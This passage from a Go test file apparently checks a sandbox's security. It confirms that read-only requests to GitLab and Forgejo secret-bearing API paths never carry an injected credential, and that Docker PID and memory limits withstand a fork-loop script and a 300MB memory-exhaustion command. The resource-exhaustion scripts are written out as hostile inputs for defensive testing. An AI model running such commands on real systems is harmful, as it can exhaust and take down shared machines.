			{"forgejo admin runner registration token", "GET", "/api/v1/admin/runners/registration-token", "", nil},
			// API reads on the git host: a Maintainer's or an admin's reads
			// include secrets, so no API read carries the credential.
			{"gitlab ci/cd variables", "GET", "/api/v4/projects/1/variables", "", nil},
			{"gitlab ci/cd variable", "GET", "/api/v4/projects/1/variables/AWS_SECRET_ACCESS_KEY", "", nil},
			{"gitlab project, whose body has runners_token", "GET", "/api/v4/projects/1", "", nil},
			{"gitlab group variables", "GET", "/api/v4/groups/acme/variables", "", nil},
			{"forgejo actions variables", "GET", "/api/v1/repos/acme/api/actions/variables", "", nil},
			{"forgejo webhooks", "GET", "/api/v1/repos/acme/api/hooks", "", nil},
			{"graphql read", "GET", "/api/graphql?query=%7Bproject%7D", "", nil},
			{"head of an api read", "HEAD", "/api/v4/projects/1/variables", "", nil},
			{"a push's ref discovery", "GET", "/acme/api.git/info/refs?service=git-receive-pack", "", nil},
			{"the dumb protocol", "GET", "/acme/api.git/info/refs", "", nil},
			{"a raw file", "GET", "/acme/api/-/raw/main/README.md", "", nil},
		} {
			got, injected := send(t, c.method, c.path, c.contentType, c.extra...)
			assert.False(t, injected, "%s: the read-only credential was set on %s %s (upstream got %q)", c.name, c.method, c.path, redact(got, e.le.Egress.Secret))
		}
	})
}

func redact(s, secret string) string { return strings.ReplaceAll(s, secret, "<secret>") }

// TestDockerAttackResources checks what stops a sandbox that tries to take
// the machine down.
func TestDockerAttackResources(t *testing.T) {
	bin := conformance.RequireDocker(t)
	network := conformance.NewDockerNetwork(t, bin, true)
	e := newAttackEnv(t, bin, network)

	t.Run("fork_bomb_stops_at_the_pid_limit", func(t *testing.T) {
		sb := e.create(t, nil)
		// Forks sleepers until fork fails, counts, then leaves them: the
		// sandbox is destroyed at the end. The count includes the shell.
		ctx, cancel := context.WithTimeout(context.Background(), 4*time.Minute)
		defer cancel()
		res, err := sb.Exec(ctx, sandbox.ExecRequest{Script: `n=0
while [ $n -lt 6000 ]; do sleep 600 & n=$((n+1)); done 2>/dev/null
ls -d /proc/[0-9]* 2>/dev/null | wc -l`, Timeout: 3 * time.Minute})
		require.NoError(t, err)
		count := strings.TrimSpace(res.Stdout)
		t.Logf("processes after the fork loop: %q (exit %d)", count, res.ExitCode)
		pids := e.docker(t, "container", "inspect", "--format", "{{.HostConfig.PidsLimit}}", sb.ID())
		assert.Equal(t, "4096", pids, "the sandbox container has a PID limit")
		if count != "" {
			var got int
			_, err := fmt.Sscan(count, &got)
			require.NoError(t, err)
			assert.LessOrEqual(t, got, 4096, "a sandbox ran more processes than its limit")
		}
		// Whatever the sandbox did, the daemon still starts others.
		other := e.create(t, nil)
		assert.Equal(t, 0, hostile(t, other, "true", nil).ExitCode)
	})

	t.Run("memory_limit_holds", func(t *testing.T) {
		sb := e.create(t, func(s *sandbox.SandboxSpec) { s.Resources = sandbox.Resources{Memory: "64Mi"} })
		res := hostile(t, sb, `head -c 300000000 /dev/zero | sort > /dev/null; echo "exit $?"`, nil)
		assert.NotContains(t, res.Stdout, "exit 0", "a sandbox with a 64Mi limit held 300MB")
		assert.Equal(t, 0, hostile(t, sb, "true", nil).ExitCode, "the sandbox itself survives the OOM kill")
	})
}
